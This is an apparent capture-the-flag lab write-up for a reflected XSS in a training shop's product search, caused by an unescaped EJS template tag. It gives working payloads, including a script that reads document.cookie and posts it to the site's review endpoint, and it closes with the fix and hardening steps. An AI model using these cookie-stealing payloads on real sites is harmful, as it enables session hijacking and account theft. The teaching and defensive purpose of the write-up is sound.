# Challenge 7 - Echo Echo (XSS, easy)

**Goal:** make the product search page run your JavaScript.
**Flag:** `CMCTF{r3fl3ct3d_scr1pt_3ch0}` (read from the `cm_loyalty` cookie by the injected script).

## Vulnerability

`views/products/list.ejs` prints the search term with the unescaped EJS tag `<%- q %>`:

```ejs
<h1>Results for "<%- q %>"</h1>
```

Every other template uses `<%= ... %>`, which HTML-escapes its output. Here the raw query is
written straight into the page, so any HTML in `q` becomes part of the document. This is a
**reflected XSS**: the attack travels in the URL and is echoed back in the response.

To make the impact concrete, `controllers/productController.js` sets a `cm_loyalty` cookie that
is **not** `HttpOnly`, so client-side JavaScript can read it:

```js
res.cookie('cm_loyalty', flag(7), { httpOnly: false, sameSite: 'lax' });
```

In a real shop this would be a session or tracking cookie; stealing it lets an attacker hijack
the victim's account.

## Exploitation

1. Search for a harmless probe first, e.g. `"><h1>test`, and notice it is rendered as real
   HTML in the "Results for ..." heading instead of being escaped.
2. Open the following URL (or send it to a victim):

   ```
   /products?q=<script>alert(document.cookie)</script>
   ```

   The script runs and shows the `cm_loyalty` cookie, which contains the flag.
3. A realistic payload exfiltrates the cookie instead of showing it. Because the lab container
   has no internet access, send it back to the shop itself, for example as a review on a product
   you own:

   ```html
   <script>
     fetch('/products/5/reviews', {
       method: 'POST',
       headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
       body: 'rating=5&comment=' + encodeURIComponent(document.cookie)
     });
   </script>
   ```

Solve script: `node solutions/07-echo-echo.js [base_url]` (prints the flag).

## Real-world reference

CVE-2026-44376: CubeCart (6.x) before 6.7.0 contains an unauthenticated reflected XSS in its
search feature, where the search term is reflected into the page without escaping. CampusMart's
product search reproduces the same class of bug with an original scenario.

## Fix

Escape the output. In EJS, use the auto-escaping tag:

```ejs
<h1>Results for "<%= q %>"</h1>
```

Additional hardening:

- Set sensitive cookies with `HttpOnly` (and `Secure` over HTTPS) so script cannot read them.
- Add a Content-Security-Policy that forbids inline scripts.
